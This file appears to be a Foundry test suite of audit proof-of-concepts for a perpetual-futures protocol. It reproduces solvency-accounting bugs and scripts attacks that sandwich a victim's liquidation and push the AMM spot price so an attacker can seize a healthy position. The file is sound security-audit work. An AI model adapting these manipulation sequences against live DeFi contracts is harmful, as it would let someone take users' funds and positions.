// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import {FixedPointMathLib} from "@solady/src/utils/FixedPointMathLib.sol";
import {SafeCastLib} from "@solady/src/utils/SafeCastLib.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";
import "../../../src/libraries/Structs.sol";
import "../../../src/libraries/Errors.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";

/// @title Repro_Solvency
/// @notice Foundry PoCs for the "solvency" execution-region audit findings, authored against the
///         pre-audit baseline (bugs PRESENT). Each test is written so it PASSES iff the vulnerability
///         is present: it asserts that the bad outcome actually occurs.
///
/// Shared mechanics used throughout:
/// - The mark price is `fairPrice(amm, index, emaAmm, emaIndex) = avg(amm, index + emaAmm - emaIndex)`.
///   Because `emaAmm` cancels the `index` term once EMAs converge, dropping the beacon INDEX does not
///   move the converged mark; instead it opens a large funding basis `(emaAmm - emaIndex)` that DRAINS
///   a long's margin over time (funding). That is the lever the unit suite uses to make a taker
///   liquidatable, and it is the lever used here.
/// - The beacon registered by Base uses an ECDSA verifier whose signer has no known key, so we move the
///   index by mocking `IBeacon.index()` (equivalent to the unit suite's `updateBeacon`).
contract Repro_Solvency is Base {
    using FixedPointMathLib for *;
    using SafeCastLib for *;

    IBeacon internal beacon;
    Perp internal perp;

    address internal attacker;
    address internal victim;
    address internal donor;
    address internal liqRec;
    address internal traderB;

    function setUp() public override {
        super.setUp();
        (IBeacon b, Perp p,) = deployBeaconAndPerp();
        beacon = b;
        perp = p;

        attacker = makeAddr("repro_attacker");
        victim = makeAddr("repro_victim");
        donor = makeAddr("repro_donor");
        liqRec = makeAddr("repro_liqRec");
        traderB = makeAddr("repro_traderB");
    }

    /* ------------------------------------------------------------------ helpers */

    /// @dev Mock the beacon index (persists across state reverts; cheatcode, not EVM state).
    function _setIndex(uint256 idx) internal {
        vm.mockCall(address(beacon), abi.encodeWithSignature("index()"), abi.encode(idx));
    }

    /// @dev Open the proven two-maker book (narrow inner + wide outer) that supports a 0.4-perp taker.
    function _openBook() internal returns (uint256 m1, uint256 m2) {
        m1 = openMaker(perp, makeAddr("m1o"), makeAddr("m1h"), 100e6, 335000000, 38700, 39540);
        m2 = openMaker(perp, makeAddr("m2o"), makeAddr("m2h"), 100e6, 70000000, 36870, 40950);
    }

    /// @dev Drive funding drain: set index, then touch across a short and a long interval.
    function _drain(uint256 idx, uint256 t1, uint256 t2) internal {
        _setIndex(idx);
        perp.touch();
        skip(t1);
        perp.touch();
        skip(t2);
        perp.touch();
    }

    function _fullTaker(uint256 id) internal view returns (uint128) {
        return int256(position(perp, id).delta.amount0()).abs().toUint128();
    }

    function _perpUsdc() internal view returns (uint256) {
        return usdc.balanceOf(address(perp));
    }

    /// @dev Sum of tracked collateral/liability buckets (what the protocol thinks it holds/owes).
    function _buckets() internal view returns (uint256) {
        SolvencyState memory ss = perp.solvencyState();
        FeeFund memory ff = perp.feeFund();
        return uint256(ss.totalMargin) + uint256(ss.badDebt) + uint256(ff.insurance) + uint256(ff.creatorFees)
            + uint256(ff.protocolFees);
    }

    /* ==================================================================== rd1-H-11 */

    /// rd1-H-11: Bad-Debt Socialization Uses Inflated totalMargin
    /// After an insolvent full taker liquidation, `accountBadDebt()` records the shortfall but
    /// `closeTaker(remainingEquity==0)` deletes the position WITHOUT removing its stale margin from
    /// `solvencyState.totalMargin`. So totalMargin keeps counting the closed position's margin and ends
    /// up strictly larger than the sum of the margins that still back live positions.
    function test_rd1_H_11_inflated_total_margin() public {
        (uint256 m1, uint256 m2) = _openBook();
        uint256 vPos = openTaker(perp, victim, victim, 10e6, 0.4e6); // long

        // Deep index drop -> heavy funding drain -> full liquidation realizes negative equity.
        _drain(INITIAL_INDEX / 2, 1 hours, 1 days);

        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, _fullTaker(vPos));

        uint128 badDebt = perp.solvencyState().badDebt;
        uint128 totalMargin = perp.solvencyState().totalMargin;

        // The only live positions are the two makers; their stored margins were never touched.
        uint256 liveMargin = uint256(position(perp, m1).margin) + uint256(position(perp, m2).margin);

        // Bug present: an insolvent close created bad debt, yet totalMargin still exceeds the margin
        // that actually backs live positions by (approximately) the deleted taker's stale margin.
        assertGt(badDebt, 0, "expected bad debt from insolvent close");
        assertGt(totalMargin, liveMargin, "totalMargin should be inflated by stale closed-position margin");
    }

    /* ==================================================================== rd2-H-02 */

    /// rd2-H-02: Insurance Spend Skews Solvency
    /// Insurance fees are removed from totalMargin when charged. When insurance later COVERS a loss,
    /// `accountBadDebt()` only debits `feeFund.insurance` and never reconciles it back into the margin
    /// buckets. The covered USDC neither leaves the contract (owner is paid 0) nor is re-credited, so the
    /// tracked buckets fall by more than the actual USDC balance: collateral becomes orphaned.
    function test_rd2_H_02_insurance_spend_skews_solvency() public {
        _openBook();
        uint256 vPos = openTaker(perp, victim, victim, 10e6, 0.4e6); // long

        // Pre-fund insurance so the coming loss is fully insurance-covered (no bad debt).
        uint128 D = 30e6;
        deal(USDC, donor, D);
        vm.startPrank(donor);
        SafeTransferLib.safeApprove(USDC, address(perp), D);
        perp.donate(D);
        vm.stopPrank();

        _drain(INITIAL_INDEX / 2, 1 hours, 1 days);

        uint256 bucketsBefore = _buckets();
        uint256 usdcBefore = _perpUsdc();

        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, _fullTaker(vPos));

        uint256 bucketsAfter = _buckets();
        uint256 usdcAfter = _perpUsdc();

        // Loss was absorbed by insurance, so no bad debt was recorded.
        assertEq(perp.solvencyState().badDebt, 0, "loss should be insurance-covered, not bad debt");

        uint256 bucketsDrop = bucketsBefore - bucketsAfter;
        uint256 usdcDrop = usdcBefore - usdcAfter; // only the liq fee actually left the contract

        // Bug present: tracked buckets dropped by MORE than the USDC that left (by ~the covered loss),
        // i.e. the insurance spend was not reconciled back into solvency accounting.
        assertGt(bucketsDrop, usdcDrop, "insurance spend not reconciled: buckets diverge from USDC held");
    }

    /* ==================================================================== rd2-H-05 */

    /// rd2-H-05: Uninsured bad debt omitted from socialization claim base
    /// When realized loss exceeds insurance, `accountBadDebt()` books only `badDebt` and does NOT add the
    /// unpaid claim to `totalMargin`. Subsequent outgoing claims are then haircut by `socializeLoss()`
    /// against `badDebt/totalMargin`. Because the denominator omits the shortfall, exits are
    /// over-haircut versus the recommended `totalMargin + badDebt` base.
    function test_rd2_H_05_uninsured_debt_omitted_from_claim_base() public {
        _openBook();
        uint256 vPos = openTaker(perp, victim, victim, 10e6, 0.4e6); // long, will be liquidated
        uint256 bPos = openTaker(perp, traderB, traderB, 30e6, -0.4e6); // short, stays healthy

        // No donation: insurance stays ~0 so the loss becomes UNINSURED bad debt.
        _drain(INITIAL_INDEX / 2, 1 hours, 1 days);

        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, _fullTaker(vPos));

        uint256 BD = uint256(perp.solvencyState().badDebt);
        uint256 TM = uint256(perp.solvencyState().totalMargin);
        assertGt(BD, 0, "expected uninsured bad debt");

        // Healthy trader B withdraws margin (no swap => a single, isolated socializeLoss call).
        uint256 X = 10e6;
        AdjustTakerParams memory ap =
            AdjustTakerParams({posId: bPos, marginDelta: -10e6, perpDelta: 0, amt1Limit: 0});

        uint256 recvBefore = usdc.balanceOf(traderB);
        vm.prank(traderB);
        perp.adjustTaker(ap);
        uint256 received = usdc.balanceOf(traderB) - recvBefore;

        uint256 feeCharged = BD - uint256(perp.solvencyState().badDebt); // socialized haircut

        // The haircut matches the BUGGY base (denominator == totalMargin, excluding bad debt) ...
        assertEq(feeCharged, X.fullMulDivUp(BD, TM), "haircut uses totalMargin base (excludes bad debt)");
        assertEq(received, X - feeCharged, "payout consistent with buggy haircut");
        // ... and is strictly larger than under the recommended (totalMargin + badDebt) claim base.
        assertGt(feeCharged, X.fullMulDivUp(BD, TM + BD), "exit is over-haircut vs corrected claim base");
    }

    /* ==================================================================== rd2-H-03 */

    /// rd2-H-03: Taker Liquidation Sandwich
    /// Taker liquidation swaps close the victim with NO victim-side quote bound (only exact perp fill +
    /// the general price-impact band). A searcher can push the AMM adversely first, forcing the victim to
    /// realize a worse `amount1`. Demonstrated by liquidating the identical victim twice from the same
    /// state (foundry state snapshot): once cleanly, once after an attacker AMM push. The sandwiched
    /// close leaves the victim strictly worse off.
    function test_rd2_H_03_liquidation_sandwich() public {
        _openBook();
        uint256 vPos = openTaker(perp, victim, victim, 10e6, 0.4e6); // long

        _drain(INITIAL_INDEX * 11 / 20, 1 hours, 1 days); // liquidatable, clean partial has positive residual

        uint128 part = _fullTaker(vPos) / 10;

        uint256 sid = vm.snapshotState();

        // Path A: honest partial liquidation.
        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, part);
        Position memory a = position(perp, vPos);
        int256 legA = int256(uint256(a.margin)) + int256(a.delta.amount1());
        uint128 badDebtA = perp.solvencyState().badDebt;

        vm.revertToState(sid);

        // Path B: attacker front-runs by pushing AMM down (a short), then the SAME partial liquidation.
        openTaker(perp, attacker, attacker, 20e6, -0.1e6);
        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, part);
        Position memory bpos = position(perp, vPos);
        int256 legB = int256(uint256(bpos.margin)) + int256(bpos.delta.amount1());
        uint128 badDebtB = perp.solvencyState().badDebt;

        // Bug present: with no victim quote protection the sandwiched close is strictly worse for the
        // victim (lower residual equity leg and/or more bad debt).
        assertTrue(legB < legA || badDebtB > badDebtA, "sandwich extracted value from the victim");
    }

    /* ==================================================================== rd2-H-01 */

    /// rd2-H-01: Spot-Mark Backstops Can Seize Healthy Positions
    /// `backstopTaker` decides seizure eligibility from `markPrice(snap.spots, ...)`, which reads the
    /// live AMM spot with no swap and no manipulation resistance. An attacker can push spot within the
    /// price-impact band to flip a not-backstoppable position into backstop range and seize the NFT.
    /// Snapshot-compared: honest attempt reverts (not eligible), manipulated attempt seizes the NFT.
    ///
    /// The flip requires the victim to sit just above the (2%) backstop threshold at the honest spot.
    /// Tuning: with index at 0.543x, funding drains the long's margin until its backstop health sits a
    /// hair above 2%; the attacker's -0.25 perp push then drops the spot-driven mark enough to flip
    /// eligibility below 2% (empirically the flip window is a ~0.2% index band around 0.543x).
    function test_rd2_H_01_spot_mark_backstop_seizes_healthy() public {
        _openBook();
        uint256 vPos = openTaker(perp, victim, victim, 10e6, 0.4e6); // long

        // Mild drain: leave the victim just above the backstop threshold at the honest spot.
        _drain(INITIAL_INDEX * 543 / 1000, 1 hours, 1 days);

        uint256 sid = vm.snapshotState();

        // Path A: honest backstop attempt (no spot manipulation) should NOT be eligible.
        bool honestSeized = _tryBackstop(vPos);

        vm.revertToState(sid);

        // Path B: attacker pushes AMM spot down, then backstops.
        openTaker(perp, attacker, attacker, 40e6, -0.25e6);
        bool manipSeized = _tryBackstop(vPos);

        // Bug present: a transient, permissionless spot move flips eligibility and seizes the NFT.
        assertFalse(honestSeized, "position was not backstoppable at honest spot");
        assertTrue(manipSeized, "manipulated spot enabled seizure");
        if (manipSeized) assertEq(perp.ownerOf(vPos), attacker, "NFT seized to attacker");
    }

    function _takerHealthBp(uint256 posId, uint256 markP) internal view returns (int256 hbp, int256 equity, uint256 val) {
        Position memory pos = position(perp, posId);
        Taker memory tk = takerDetails(perp, posId);
        Cumulatives memory c = perp.cumulatives();
        int256 d0 = int256(pos.delta.amount0());
        int256 d1 = int256(pos.delta.amount1());
        int256 funding = d0 * (c.fundingX96 - pos.lastCumlFundingX96) / int256(Q96);
        uint256 util;
        if (d0 > 0) util = uint256(d0) * (c.longUtilPaymentsX96 - tk.lastLongUtilPaymentsX96) / Q96;
        int256 settled = int256(uint256(pos.margin)) - funding - int256(util);
        int256 perpVal = d0 * int256(markP) / int256(Q96);
        val = uint256(perpVal < 0 ? -perpVal : perpVal);
        equity = settled + perpVal + d1;
        hbp = equity <= 0 ? int256(0) : (equity * 1e6 / int256(val + 1));
    }

    function _tryLiqNotLiquidatable(uint256 posId) internal returns (bool blockedByGate) {
        vm.prank(liqRec);
        try perp.liquidateTaker(posId, liqRec, _fullTaker(posId)) {
            blockedByGate = false;
        } catch (bytes memory reason) {
            blockedByGate = bytes4(reason) == NotLiquidatable.selector;
        }
    }

    /// @dev Open a throwaway short to push the AMM spot down (external so it can be tried in try/catch).
    function extPush(int256 d) external {
        openTaker(
            perp,
            makeAddr(string(abi.encodePacked("pusher", vm.toString(d), vm.toString(block.timestamp)))),
            attacker,
            200e6,
            d
        );
    }

    /// @dev Push the AMM to the price-impact floor: apply the largest short that still clears the band.
    function _pushShortToFloor() internal {
        int256 sz = -0.05e6;
        int256 lastGood = 0;
        while (sz > -6e6) {
            uint256 t = vm.snapshotState();
            bool ok;
            try this.extPush(sz) { ok = true; } catch { ok = false; }
            vm.revertToState(t);
            if (ok) {
                lastGood = sz;
                sz -= 0.05e6;
            } else {
                break;
            }
        }
        require(lastGood != 0, "cannot push AMM lower");
        this.extPush(lastGood);
    }

    function _tryBackstop(uint256 posId) internal returns (bool ok) {
        uint128 marginIn = 100e6; // ample, so failure means "not eligible", not "under-margined"
        deal(USDC, attacker, marginIn);
        vm.startPrank(attacker);
        SafeTransferLib.safeApprove(USDC, address(perp), marginIn);
        try perp.backstopTaker(posId, marginIn, attacker) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();
    }

    /* ==================================================================== rd3-H-09 */

    /// rd3-H-09: Mark-AMM divergence hides executable insolvency
    /// Taker liquidation eligibility is gated on the blended MARK, but the position settles against the
    /// AMM. A MULTI-SWAP ratchet pushes the AMM down to the price-impact floor each step while the mark's
    /// AMM-EMA lags high; the mark therefore stays materially above the executable AMM price. The long's
    /// equity at the executable AMM price falls below its liquidation threshold (it SHOULD be liquidatable),
    /// yet the mark-based gate still reports "healthy" and blocks liquidation (`NotLiquidatable`).
    ///
    /// Assertion corrected vs. the original single-swap stub: in this module set the mark-vs-AMM gap is
    /// bounded by the price-impact band (post-swap AMM >= 0.9x the AMM-EMA, so mark = avg(amm, emaAmm) is at
    /// most ~5.5% above the executable price). Consequently strict negative-equity-at-AMM can never coincide
    /// with a blocked liquidation: by the time executable equity crosses zero the lagging mark has caught
    /// down under the 5% liq threshold and liquidation is no longer blocked. The faithful, demonstrable
    /// exploit is therefore that the gate hides an already-liquidatable (under-collateralized at the
    /// executable price) position, not one at strictly negative equity. That is exactly the finding's
    /// mechanism: eligibility keys off the mark, so executable-price risk is shielded from liquidation.
    function test_rd3_H_09_mark_amm_divergence_hides_insolvency() public {
        _openBook();
        // Deep low-range makers add short capacity so the AMM (executable) price can be ratcheted far
        // enough below the lagging mark to cross the liq threshold. (Tuning only; affects this market.)
        openMaker(perp, makeAddr("h09_dm1o"), makeAddr("h09_dm1h"), 150e6, 50000000, 33000, 36870);
        openMaker(perp, makeAddr("h09_dm2o"), makeAddr("h09_dm2h"), 150e6, 50000000, 30000, 33000);

        // Higher-leverage long so a reachable AMM drop pushes it under its liq threshold at the executable
        // price while the lagging mark still reads healthy.
        uint256 vPos = openTaker(perp, victim, victim, 12e6, 0.8e6);
        (,, uint256 ammBefore,) = perp.poolState();

        uint24 liqMr = position(perp, vPos).liqMarginRatio;
        bool demonstrated;
        for (uint256 i = 0; i < 20 && !demonstrated; i++) {
            _pushShortToFloor(); // push AMM to the price-impact floor (max mark-vs-AMM divergence)
            (,, uint256 amm,) = perp.poolState();
            (int256 hAmm,,) = _takerHealthBp(vPos, amm);
            // Under liq threshold at the executable AMM price, but is the mark gate still blocking?
            if (hAmm > 0 && hAmm < int256(uint256(liqMr))) {
                uint256 s = vm.snapshotState();
                bool blocked = _tryLiqNotLiquidatable(vPos);
                vm.revertToState(s);
                if (blocked) demonstrated = true;
            }
            if (!demonstrated) {
                // Let the AMM-EMA catch down so the next push can reach a lower floor.
                perp.touch();
                skip(4 minutes);
                perp.touch();
            }
        }
        assertTrue(demonstrated, "reached mark-hides-executable-liquidatability regime");

        (,, uint256 ammAfter,) = perp.poolState();
        assertLt(ammAfter, ammBefore, "AMM (executable) price deteriorated");

        // At the executable AMM price the position is BELOW its liquidation threshold (still positive
        // equity, so the risk is hidden rather than yet realized) ...
        (int256 hAmmFinal, int256 eqAmm,) = _takerHealthBp(vPos, ammAfter);
        assertGt(eqAmm, 0, "positive equity at AMM: hidden risk, not yet a realized loss");
        assertLt(hAmmFinal, int256(uint256(liqMr)), "under-collateralized at the executable AMM price");

        // ... yet the mark-gated liquidation is blocked: eligibility ignores the worse executable price.
        // (Resolve the perp amount before expectRevert so its view call doesn't consume the expectation.)
        uint128 full = _fullTaker(vPos);
        vm.expectRevert(NotLiquidatable.selector);
        vm.prank(liqRec);
        perp.liquidateTaker(vPos, liqRec, full);
    }

    /* ==================================================================== rd1-H-07 */

    /// rd1-H-07: Insurance Fund Charged For Solvent Positions (mechanism H fix — FLIPPED to assert the
    /// fixed outcome). On FULL maker liquidation the pre-fix bad-debt step used
    /// `equity = netMargin + pos.delta.amount1()` and IGNORED the residual perp `amount0()`. With a
    /// negative USD leg, `accountBadDebt()` drew insurance / recorded bad debt on a position that is
    /// solvent once the retained residual perp is valued. The H conversion-parity fix preserves both
    /// residual legs in the taker delta and books no bad debt at conversion, so a solvent converted
    /// maker never touches insurance.
    ///
    /// Baseline (src reverted): `badDebt > 0 || insuranceSpent` and `amount1 == 0`.
    /// With H: insurance/bad-debt untouched, and the residual quote leg is preserved (`amount1 != 0`).
    function test_rd1_H_07_solvent_maker_residual_not_charged() public {
        // Index UP so the taker-facing maker leg loses; a moderate drain makes the maker liquidatable
        // while its settled margin (net of fees) stays positive: the position is genuinely SOLVENT.
        uint256 m1 = openMaker(perp, makeAddr("h07_m1o"), makeAddr("h07_m1h"), 100e6, 335000000, 38700, 39540);
        openMaker(perp, makeAddr("h07_m2o"), makeAddr("h07_m2h"), 100e6, 70000000, 36870, 40950);
        openTaker(perp, victim, victim, 10e6, 0.4e6); // consumes maker1 liquidity

        _setIndex(INITIAL_INDEX * 3 / 2);
        perp.touch();
        skip(1 hours);
        perp.touch();
        skip(1 weeks);
        perp.touch();

        uint128 insuranceBefore = perp.feeFund().insurance;
        uint128 badDebtBefore = perp.solvencyState().badDebt;

        vm.prank(liqRec);
        perp.liquidateMaker(m1, liqRec, makerDetails(perp, m1).liquidity); // full removal

        Position memory pos = position(perp, m1);

        // Solvent conversion draws no insurance and books no bad debt (the flip of the exploit).
        assertEq(perp.feeFund().insurance, insuranceBefore, "insurance untouched for solvent residual");
        assertEq(perp.solvencyState().badDebt, badDebtBefore, "no bad debt booked at conversion");
        // The residual perp is retained AND its quote leg is preserved in the taker delta (not zeroed).
        assertTrue(pos.delta.amount0() != 0, "residual perp exposure retained");
        assertTrue(pos.delta.amount1() != 0, "quote leg preserved in the taker delta");
        assertGt(pos.margin, 0, "settled margin positive: position is solvent, not merely deferred");
    }

    /* ==================================================================== rd2-H-06 */

    /// rd2-H-06: the shipped h-07 fix (47ca72b) replaced the bad-debt netting with a bare
    /// `if (netMargin < 0) revert NegativeMargin()` in the liquidateMaker conversion branch, which
    /// left a fee-insolvent maker holding a residual perp UN-LIQUIDATABLE (the permissionless
    /// liquidation reverted forever). H supersedes that: a fee shortfall folds into the quote leg,
    /// margin goes to 0, the liquidation always completes, and the converted taker stays permissionlessly
    /// liquidatable so its true equity is settled through accountBadDebt on the taker close.
    function test_rd2_H_06_fee_insolvent_maker_residual_stays_liquidatable() public {
        uint256 m1 = openMaker(perp, makeAddr("h06_m1o"), makeAddr("h06_m1h"), 100e6, 335000000, 38700, 39540);
        openMaker(perp, makeAddr("h06_m2o"), makeAddr("h06_m2h"), 100e6, 70000000, 36870, 40950);
        openTaker(perp, victim, victim, 10e6, 0.4e6);

        _setIndex(INITIAL_INDEX * 3 / 2);
        perp.touch();
        skip(1 hours);
        perp.touch();
        skip(12 weeks); // heavy drain: settled maker margin (net of fees) goes negative
        perp.touch();

        uint128 badDebtBefore = perp.solvencyState().badDebt;

        // The permissionless liquidation MUST complete (no bare NegativeMargin revert).
        vm.prank(liqRec);
        perp.liquidateMaker(m1, liqRec, makerDetails(perp, m1).liquidity);

        Position memory pos = position(perp, m1);
        assertTrue(pos.delta.amount0() != 0, "residual perp exposure retained");
        assertEq(pos.margin, 0, "fee shortfall folded into the quote leg; margin floored at 0");
        assertEq(perp.solvencyState().badDebt, badDebtBefore, "no bad debt booked at conversion");

        // The converted taker stays permissionlessly liquidatable; closing it realizes true equity.
        vm.prank(liqRec);
        perp.liquidateTaker(m1, liqRec, _fullTaker(m1));
        assertGt(perp.solvencyState().badDebt, badDebtBefore, "taker close settles realized bad debt");
    }
}
